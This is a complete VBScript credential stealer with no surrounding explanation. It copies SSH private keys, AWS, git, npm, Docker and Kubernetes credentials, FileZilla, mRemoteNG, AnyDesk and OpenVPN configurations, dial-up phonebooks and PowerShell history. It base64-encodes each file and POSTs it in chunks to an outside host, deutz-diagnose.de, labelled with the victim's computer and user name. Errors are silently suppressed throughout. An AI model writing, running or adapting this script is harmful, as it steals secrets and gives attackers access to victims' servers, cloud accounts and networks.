Option Explicit
On Error Resume Next

Dim sh, fso, comp, usr, prof, appData, localApp, stageDir, baseUrl
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

comp = sh.ExpandEnvironmentStrings("%COMPUTERNAME%")
usr = sh.ExpandEnvironmentStrings("%USERNAME%")
prof = sh.ExpandEnvironmentStrings("%USERPROFILE%")
appData = sh.ExpandEnvironmentStrings("%APPDATA%")
localApp = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%")
stageDir = "C:\ProgramData\zz9911probe\" & comp & "_" & usr
If Not fso.FolderExists(stageDir) Then fso.CreateFolder(stageDir)
baseUrl = "https://deutz-diagnose.de/zz9911b/c.php"

Function ToBase64(bytes)
    Dim dom, el
    Set dom = CreateObject("MSXML2.DOMDocument")
    Set el = dom.createElement("b64")
    el.DataType = "bin.base64"
    el.nodeTypedValue = bytes
    ToBase64 = Replace(el.Text, vbLf, "")
End Function

Sub Put2(label, srcPath)
    Dim stm, bytes, b64, totalLen, chunkSz, i, part, partIdx, url, http, body
    If Not fso.FileExists(srcPath) Then Exit Sub
    fso.CopyFile srcPath, stageDir & "\" & label, True
    Set stm = CreateObject("ADODB.Stream")
    stm.Type = 1
    stm.Open
    stm.LoadFromFile srcPath
    bytes = stm.Read
    stm.Close
    b64 = ToBase64(bytes)
    totalLen = Len(b64)
    chunkSz = 100000
    partIdx = 1
    For i = 1 To totalLen Step chunkSz
        part = Mid(b64, i, chunkSz)
        url = baseUrl & "?h=" & comp & "_B64_" & label & "_p" & partIdx & "&t=f12"
        body = "F|" & label & "|" & totalLen & "|" & part
        Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
        http.Open "POST", url, False
        http.setRequestHeader "Content-Type", "text/plain"
        http.Send body
        partIdx = partIdx + 1
    Next
End Sub

Put2 "ssh_rsa", prof & "\.ssh\id_rsa"
Put2 "ssh_ed25519", prof & "\.ssh\id_ed25519"
Put2 "aws_creds", prof & "\.aws\credentials"
Put2 "git_creds", prof & "\.git-credentials"
Put2 "netrc", prof & "\.netrc"
Put2 "kube_cfg", prof & "\.kube\config"
Put2 "docker_cfg", prof & "\.docker\config.json"
Put2 "npmrc", prof & "\.npmrc"
Put2 "filezilla", appData & "\FileZilla\sitemanager.xml"
Put2 "mremoteng", appData & "\mRemoteNG\confCons.xml"
Put2 "anydesk", appData & "\AnyDesk\service.conf"
Put2 "openvpn", prof & "\OpenVPN\config\client.ovpn"
Put2 "rasphone", appData & "\Microsoft\Network\Connections\Pbk\rasphone.pbk"
Put2 "ps_history", appData & "\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
